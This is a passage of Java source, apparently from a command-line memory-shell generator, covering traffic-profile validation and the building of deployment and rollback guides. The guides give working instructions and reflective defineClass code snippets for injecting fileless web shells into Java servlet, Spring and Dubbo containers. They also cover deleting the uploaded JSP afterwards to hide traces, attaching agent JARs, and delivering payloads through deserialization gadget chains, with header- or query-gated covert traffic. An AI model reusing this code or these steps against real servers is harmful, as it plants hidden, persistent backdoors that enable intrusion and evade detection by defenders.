            probeResult.respHeaderName = probe.getRespHeaderName();
        }
        return probeResult;
    }

    private static void appendProbeGuideLine(StringBuilder sb, MemShellResult result) {
        ProbeConfig probe = result.getShellConfig().getProbe();
        if (probe == null) {
            return;
        }
        ProbeMethod method = probe.getProbeMethod() == null ? ProbeMethod.ResponseBody : probe.getProbeMethod();
        if (method == ProbeMethod.ResponseHeader) {
            sb.append("Probe Mode: ResponseHeader (Header: ")
                    .append(valueOrEmpty(probe.getRespHeaderName())).append(")\n");
        } else {
            sb.append("Probe Mode: ").append(method.name()).append("\n");
        }
    }

    private static void validateTrafficProfile(CliRequest.TrafficProfile profile, String component, CliRequest.TrafficMatch legacyMatch) {
        if (profile.request == null || profile.response == null) {
            throw new IllegalArgumentException("invalid traffic_profile: request and response are required");
        }
        String comp = canonicalComponent(valueOrEmpty(component));
        boolean nativeDubbo = "dubbo_filter".equals(comp) || "dubbo_exporter".equals(comp)
                || "dubbo_service".equals(comp);
        String method = valueOrDefault(profile.request.method, "POST").toUpperCase(Locale.ROOT);
        if (!("GET".equals(method) || "POST".equals(method) || "PUT".equals(method) || "PATCH".equals(method))) {
            throw new IllegalArgumentException("unsupported_combination request.method=" + method);
        }
        String encoding = valueOrDefault(profile.request.encoding, "raw").toLowerCase(Locale.ROOT);
        String responseEncoding = valueOrDefault(profile.response.encoding, "raw").toLowerCase(Locale.ROOT);
        validateEncoding(encoding, "request");
        validateEncoding(responseEncoding, "response");
        if (profile.request.match != null) {
            for (CliRequest.TrafficRule rule : profile.request.match) {
                if (rule == null) throw new IllegalArgumentException("unsupported_combination traffic_profile.match=null");
                String location = valueOrEmpty(rule.location).trim().toLowerCase(Locale.ROOT);
                String op = valueOrDefault(rule.op, "exact").toLowerCase(Locale.ROOT);
                if (nativeDubbo && !"header".equals(location)) {
                    throw new IllegalArgumentException("unsupported_combination dubbo match.location=" + location);
                }
                if (!("header".equals(location) || "query".equals(location) || "cookie".equals(location)
                        || "content_type".equals(location) || "path".equals(location))) {
                    throw new IllegalArgumentException("unsupported_combination match.location=" + location);
                }
                if (!("exact".equals(op) || "prefix".equals(op) || "contains".equals(op) || "exists".equals(op))) {
                    throw new IllegalArgumentException("unsupported_combination match.op=" + op);
                }
                if (("header".equals(location) || "query".equals(location) || "cookie".equals(location))
                        && valueOrEmpty(rule.name).trim().isEmpty()) {
                    throw new IllegalArgumentException("unsupported_combination match.name is required");
                }
                if ("exists".equals(op) && !valueOrEmpty(rule.value).isEmpty()) {
                    throw new IllegalArgumentException("unsupported_combination match.exists value must be empty");
                }
            }
        }
        if (profile.request.carrier == null || profile.response.carrier == null) {
            throw new IllegalArgumentException("invalid traffic_profile: carriers are required");
        }
        if ("GET".equals(method) && isBodyCarrier(profile.request.carrier.type)
                && !isRawWebSocketComponent(component)) {
            throw new IllegalArgumentException("unsupported_combination GET request body carrier");
        }
        validateCarrier(profile.request.carrier.type, encoding, true);
        validateCarrier(profile.response.carrier.type, responseEncoding, false);
        validateCarrierField(profile.request.carrier, true);
        validateCarrierField(profile.response.carrier, false);
        if (profile.response.statusCode < 0 || profile.response.statusCode > 599
                || (profile.response.statusCode != 0 && profile.response.statusCode < 100)) {
            throw new IllegalArgumentException("unsupported_combination response.status_code=" + profile.response.statusCode);
        }
        if (profile.response.fallbackStatus < 0 || profile.response.fallbackStatus > 599
                || (profile.response.fallbackStatus != 0 && profile.response.fallbackStatus < 100)) {
            throw new IllegalArgumentException("unsupported_combination response.fallback_status=" + profile.response.fallbackStatus);
        }
        validateTemplate(profile.request.carrier, true);
        validateTemplate(profile.response.carrier, false);
    }

    private static boolean isBodyCarrier(String carrier) {
        String type = valueOrDefault(carrier, "raw_body").toLowerCase(Locale.ROOT);
        return "raw_body".equals(type) || "template".equals(type)
                || "form_field".equals(type) || "multipart_field".equals(type);
    }

    private static void validateTemplate(CliRequest.Carrier carrier, boolean request) {
        if (carrier == null || !"template".equalsIgnoreCase(valueOrDefault(carrier.type, "raw_body"))) return;
        String template = valueOrEmpty(carrier.template);
        if (template.indexOf("{{payload}}") < 0 || template.indexOf("{{payload}}") != template.lastIndexOf("{{payload}}")) {
            throw new IllegalArgumentException("unsupported_combination " + (request ? "request" : "response") + ".template must contain one {{payload}}");
        }
        if (carrier.leftAnchor != null && carrier.leftAnchor.indexOf("{{") >= 0) {
            throw new IllegalArgumentException("unsupported_combination template.left_anchor contains placeholder");
        }
        if (carrier.rightAnchor != null && carrier.rightAnchor.indexOf("{{") >= 0) {
            throw new IllegalArgumentException("unsupported_combination template.right_anchor contains placeholder");
        }
        if (!request) {
            for (String token : new String[]{"{{timestamp}}", "{{timestamp_ms}}", "{{uuid}}", "{{rand_hex:"}) {
                if (template.indexOf(token) >= 0) {
                    throw new IllegalArgumentException("unsupported_combination response.template dynamic placeholder");
                }
            }
        }
    }

    private static void validateCarrierField(CliRequest.Carrier carrier, boolean request) {
        String type = valueOrDefault(carrier.type, "raw_body").toLowerCase(Locale.ROOT);
        boolean needsField = "form_field".equals(type) || "multipart_field".equals(type)
                || "header".equals(type) || "cookie".equals(type) || "query".equals(type);
        if (needsField && valueOrEmpty(carrier.fieldName).trim().isEmpty()) {
            throw new IllegalArgumentException("unsupported_combination " + (request ? "request" : "response") + ".carrier.field_name is required");
        }
        if (!request && !("raw_body".equals(type) || "template".equals(type) || "header".equals(type) || "cookie".equals(type))) {
            throw new IllegalArgumentException("unsupported_combination response.carrier.type=" + type);
        }
    }

    private static void validateEncoding(String encoding, String side) {
        if (!("raw".equals(encoding) || "base64".equals(encoding) || "base64url".equals(encoding) || "hex".equals(encoding))) {
            throw new IllegalArgumentException("unsupported_combination " + side + ".encoding=" + encoding);
        }
    }

    private static void validateCarrier(String carrier, String encoding, boolean request) {
        String type = valueOrDefault(carrier, "raw_body").toLowerCase(Locale.ROOT);
        if (!("raw_body".equals(type) || "template".equals(type) || "form_field".equals(type)
                || "multipart_field".equals(type) || "header".equals(type) || "cookie".equals(type) || "query".equals(type))) {
            throw new IllegalArgumentException("unsupported_combination carrier.type=" + type);
        }
        if (!request && !("raw_body".equals(type) || "template".equals(type) || "header".equals(type) || "cookie".equals(type))) {
            throw new IllegalArgumentException("unsupported_combination response.carrier.type=" + type);
        }
        if (("template".equals(type) || "form_field".equals(type) || "header".equals(type) || "cookie".equals(type) || "query".equals(type))
                && "raw".equals(encoding)) {
            throw new IllegalArgumentException("unsupported_combination carrier encoding raw");
        }
    }

    private static String valueOrEmpty(String value) {
        return value == null ? "" : value;
    }


    private static String valueOrDefault(String value, String fallback) {
        return value == null || value.trim().isEmpty() ? fallback : value.trim();
    }

    private static String[] flattenRules(CliRequest.TrafficRule[] rules) {
        if (rules == null || rules.length == 0) return new String[0];
        String[] out = new String[rules.length * 4];
        for (int i = 0; i < rules.length; i++) {
            CliRequest.TrafficRule rule = rules[i];
            out[i * 4] = rule == null ? "" : valueOrEmpty(rule.location);
            out[i * 4 + 1] = rule == null ? "" : valueOrEmpty(rule.name);
            out[i * 4 + 2] = rule == null ? "exact" : valueOrDefault(rule.op, "exact");
            out[i * 4 + 3] = rule == null ? "" : valueOrEmpty(rule.value);
        }
        return out;
    }

    private static String[] flattenHeaders(java.util.Map<String, String> headers) {
        return flattenMap(headers);
    }

    private static String[] flattenMap(Map<String, String> values) {
        if (values == null || values.isEmpty()) return new String[0];
        List<String> keys = new ArrayList<>(values.keySet());
        Collections.sort(keys);
        String[] out = new String[keys.size() * 2];
        int i = 0;
        for (String key : keys) {
            out[i++] = valueOrEmpty(key);
            out[i++] = valueOrEmpty(values.get(key));
        }
        return out;
    }

    private static boolean hasHeader(java.util.Map<String, String> headers, String expected) {
        if (headers == null) return false;
        for (String key : headers.keySet()) if (expected.equalsIgnoreCase(key)) return true;
        return false;
    }

    private static int maxEncodedRequestBytes(CliRequest.RequestSpec request) {
        String encoding = valueOrDefault(request.encoding, "raw").toLowerCase(Locale.ROOT);
        int max = 5 * 1024 * 1024;
        if ("base64".equals(encoding) || "base64url".equals(encoding)) max = 7 * 1024 * 1024;
        if ("hex".equals(encoding)) max = 12 * 1024 * 1024;
        return max;
    }

    private static String artifactBaseName(String fqcn) {
        String name = simpleName(fqcn);
        int lambdaIdx = name.indexOf("$Proxy0$$Lambda$");
        if (lambdaIdx > 0) {
            return name.substring(0, lambdaIdx);
        }
        return name;
    }

    private static String simpleName(String fqcn) {
        int idx = fqcn.lastIndexOf('.');
        return idx >= 0 ? fqcn.substring(idx + 1) : fqcn;
    }

    private static String buildDeployGuide(CliRequest req, String componentType, int targetJdk, String packer, String urlPattern,
                                           String mode, String name, String value, MemShellResult result) {
        StringBuilder sb = new StringBuilder();
        sb.append("Target: ").append(req.container).append(" / ").append(componentType)
                .append(" (JDK ").append(targetJdk).append(")\n");
        sb.append("Packer: ").append(packer).append("\n");
        sb.append("Connector Class: ").append(result.getShellClassName()).append("\n");
        sb.append("Injector Class: ").append(result.getInjectorClassName()).append("\n");
        String component = canonicalComponent(req.component);
        if ("filter".equals(component) || "jakarta_filter".equals(component)
                || "servlet".equals(component) || "jakarta_servlet".equals(component)
                || "spring_controller".equals(component) || "spring_jakarta_controller".equals(component)
                || "spring_webflux_handler_method".equals(component)
                || "spring_webflux_handler_function".equals(component)
                || "raw_websocket".equals(component) || "jakarta_raw_websocket".equals(component)
                || "websocket".equals(component) || "jakarta_websocket".equals(component)) {
            sb.append("URL Pattern: ").append(urlPattern).append("\n");
        }
        boolean dubboAttachment = "dubbo_filter".equals(component)
                || "dubbo_exporter".equals(component)
                || "dubbo_service".equals(component);
        if ("header".equals(mode)) {
            sb.append(dubboAttachment ? "Traffic Gate: Dubbo Attachment " : "Traffic Gate: HTTP Header ")
                    .append(name).append(" contains ").append(value).append("\n");
        } else if ("req_param".equals(mode)) {
            sb.append("Traffic Gate: URL Query ?").append(name).append("=").append(value).append("\n");
        } else {
            sb.append("Traffic Gate: none\n");
        }
        appendProbeGuideLine(sb, result);
        if ("jsp".equals(packer) || "JSP".equals(packer) || packer.contains("JSP")) {
            sb.append("Deploy: Upload the generated ")
                    .append(packer.contains("JSPX") ? ".jspx" : ".jsp")
                    .append(" into the web root and request it once via HTTP GET to register the in-memory component, then remove the file from disk.");
        } else {
            appendDeployGuideSection(sb, packer, result.getInjectorClassName());
        }
        return sb.toString();
    }

    private static void appendDeployGuideSection(StringBuilder sb, String packer, String injectorClassName) {
        if ("class".equals(packer)) {
            sb.append("Deploy: Load the generated Injector .class bytes into the target JVM and instantiate its no-arg constructor.\n");
            sb.append("#### Deployment Steps\n");
            sb.append("1. Prerequisite: Raw .class payloads require an existing JVM bytecode execution entry. To deploy directly into a web root without an existing entry, switch the Packer to JSP or JSPX.\n");
            sb.append("2. Option A (Connected Java Site): Open Code Execution -> Class Bytecode on an existing site and upload/execute the generated .class file.\n");
            sb.append("3. Option B (Custom Loader Entry): Resolve the target ClassLoader and define + instantiate the injector class:\n");
            sb.append("```java\n");
            sb.append("byte[] bytes = java.nio.file.Files.readAllBytes(java.nio.file.Paths.get(\"injector.class\"));\n");
            sb.append("ClassLoader cl = Thread.currentThread().getContextClassLoader();\n");
            sb.append("java.lang.reflect.Method define = ClassLoader.class.getDeclaredMethod(\"defineClass\", String.class, byte[].class, int.class, int.class);\n");
            sb.append("define.setAccessible(true);\n");
            sb.append("Class<?> cls = (Class<?>) define.invoke(cl, \"").append(injectorClassName).append("\", bytes, 0, bytes.length);\n");
            sb.append("cls.getDeclaredConstructor().newInstance();\n");
            sb.append("```");
            return;
        }
        sb.append("Deploy: ").append(deployInstruction(packer));
        if ("base64".equals(packer) || Packers.DefaultBase64.equals(packer)
                || Packers.Base64URLEncoded.equals(packer) || Packers.GzipBase64.equals(packer)) {
            sb.append("\n#### Deployment Steps\n");
            sb.append("1. Prerequisite: Encoded class payloads require an existing JVM bytecode loading entry. For direct file deployment into a web root, switch the Packer to JSP or JSPX.\n");
            sb.append("2. Option A (Connected Java Site): Decode the artifact to a .class file (or pass bytes directly) and load it via Code Execution -> Class Bytecode.\n");
            sb.append("3. Option B (Target JVM Loader Snippet): Decode with the target application ClassLoader and invoke the no-arg constructor:\n");
            sb.append("```java\n");
            if (Packers.Base64URLEncoded.equals(packer)) {
                sb.append("byte[] bytes = java.util.Base64.getUrlDecoder().decode(payload.trim());\n");
            } else if (Packers.GzipBase64.equals(packer)) {
                sb.append("byte[] gz = java.util.Base64.getDecoder().decode(payload.trim());\n");
                sb.append("java.io.ByteArrayOutputStream baos = new java.io.ByteArrayOutputStream();\n");
                sb.append("try (java.util.zip.GZIPInputStream gis = new java.util.zip.GZIPInputStream(new java.io.ByteArrayInputStream(gz))) {\n");
                sb.append("    byte[] buf = new byte[4096];\n");
                sb.append("    int n;\n");
                sb.append("    while ((n = gis.read(buf)) != -1) baos.write(buf, 0, n);\n");
                sb.append("}\n");
                sb.append("byte[] bytes = baos.toByteArray();\n");
            } else {
                sb.append("byte[] bytes = java.util.Base64.getDecoder().decode(payload.trim());\n");
            }
            sb.append("ClassLoader cl = Thread.currentThread().getContextClassLoader();\n");
            sb.append("java.lang.reflect.Method define = ClassLoader.class.getDeclaredMethod(\"defineClass\", String.class, byte[].class, int.class, int.class);\n");
            sb.append("define.setAccessible(true);\n");
            sb.append("Class<?> cls = (Class<?>) define.invoke(cl, \"").append(injectorClassName).append("\", bytes, 0, bytes.length);\n");
            sb.append("cls.getDeclaredConstructor().newInstance();\n");
            sb.append("```");
        }
    }

    private static String deployInstruction(String packer) {
        if ("base64".equals(packer) || Packers.DefaultBase64.equals(packer)) {
            return "Base64-decode and load the Injector class via ClassLoader.defineClass() and instantiate it (newInstance()) in the target JVM.";
        }
        if (Packers.Base64URLEncoded.equals(packer)) {
            return "Base64URL-decode and load the Injector class via ClassLoader.defineClass() and instantiate it (newInstance()) in the target JVM.";
        }
        if (Packers.GzipBase64.equals(packer)) {
            return "Base64-decode and GZIP-decompress the payload, then load the Injector class via ClassLoader.defineClass() and instantiate it (newInstance()) in the target JVM.";
        }
        if (Packers.FilelessAgent.equals(packer)) {
            return "Load the generated bootstrap class into the target JVM and invoke its agent entry point.";
        }
        if (Packers.AgentJar.equals(packer) || Packers.AgentJarWithJDKAttacher.equals(packer)
                || Packers.AgentJarWithJREAttacher.equals(packer)) {
            return "Attach the generated agent JAR with the JDK or JRE attacher, or start the target JVM with -javaagent.";
        }
        if (PackerRegistry.getInstance().get(packer) instanceof JarPacker) {
            return "Place the generated JAR on the target classpath and trigger the Injector class loading.";
        }
        if (packer.contains("JavaCommons") || packer.contains("Hessian")) {
            return "Send the serialized payload to the target deserialization sink; the gadget chain defines and instantiates the Injector.";
        }
        return "Submit the payload through the runtime that consumes the selected packer format, then instantiate the Injector.";
    }

    private static String buildRollbackGuide(CliRequest req, String componentType, String packer, MemShellResult result) {
        StringBuilder sb = new StringBuilder();
        int step = 1;
        if ("jsp".equals(packer) || "JSP".equals(packer) || packer.contains("JSP")) {
            sb.append(step++).append(". Remove the uploaded ")
                    .append(packer.contains("JSPX") ? ".jspx" : ".jsp")
                    .append(" file from the web root immediately after injection.\n");
        } else if ("class".equals(packer)) {
            sb.append(step++).append(". Discard the generated Injector .class payload.\n");
        } else if (PackerRegistry.getInstance().get(packer) instanceof JarPacker) {
            sb.append(step++).append(". Remove the deployed JAR or detach the agent from the target JVM.\n");
        } else if (Packers.FilelessAgent.equals(packer)) {
            sb.append(step++).append(". Remove the delivered bootstrap class and detach the agent from the target JVM.\n");
        } else if (packer.contains("JavaCommons") || packer.contains("Hessian")) {
            sb.append(step++).append(". Remove the serialized payload from its transport.\n");
        } else {
            sb.append(step++).append(". Remove the delivered payload from its transport.\n");
        }
        sb.append(step).append(". Unregister ").append(result.getShellClassName())
                .append(" from the ").append(req.container).append(" ").append(componentType)
                .append(" registry or restart the application container to clear all in-memory components.");
        return sb.toString();
    }

    private static byte[] loadConnectorBytes() throws Exception {
        try (InputStream is = Main.class.getResourceAsStream(CONNECTOR_RESOURCE)) {
            if (is == null) {
                throw new IllegalStateException("missing embedded connector resource: " + CONNECTOR_RESOURCE);
            }
            return readAll(is, 256 * 1024);
        }
    }

    private static String loadConnectorSha256() {
        try (InputStream is = Main.class.getResourceAsStream(CONNECTOR_SHA256_RESOURCE)) {
            if (is == null) {
                return "";
            }
            return new String(readAll(is, 1024), StandardCharsets.UTF_8).trim();
        } catch (Exception e) {
            return "";
        }
    }

    private static byte[] readAll(InputStream is, int maxBytes) throws Exception {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buf = new byte[4096];
        int total = 0;
        int n;
        while ((n = is.read(buf)) != -1) {
            total += n;
            if (total > maxBytes) {
                throw new IllegalArgumentException("input exceeds max size of " + maxBytes + " bytes");
            }
            out.write(buf, 0, n);
        }
        return out.toByteArray();
    }

    private static String sha256Hex(byte[] data) throws Exception {
        MessageDigest md = MessageDigest.getInstance("SHA-256");
        byte[] digest = md.digest(data);
        StringBuilder sb = new StringBuilder(digest.length * 2);
        for (byte b : digest) {
            sb.append(Character.forDigit((b >> 4) & 0xF, 16));
            sb.append(Character.forDigit(b & 0xF, 16));
        }
        return sb.toString();
    }

    private static void fail(String message) {
        writeUtf8Line(System.err, "{\"error\":" + GSON.toJson(message) + "}");
        System.exit(1);
    }
}
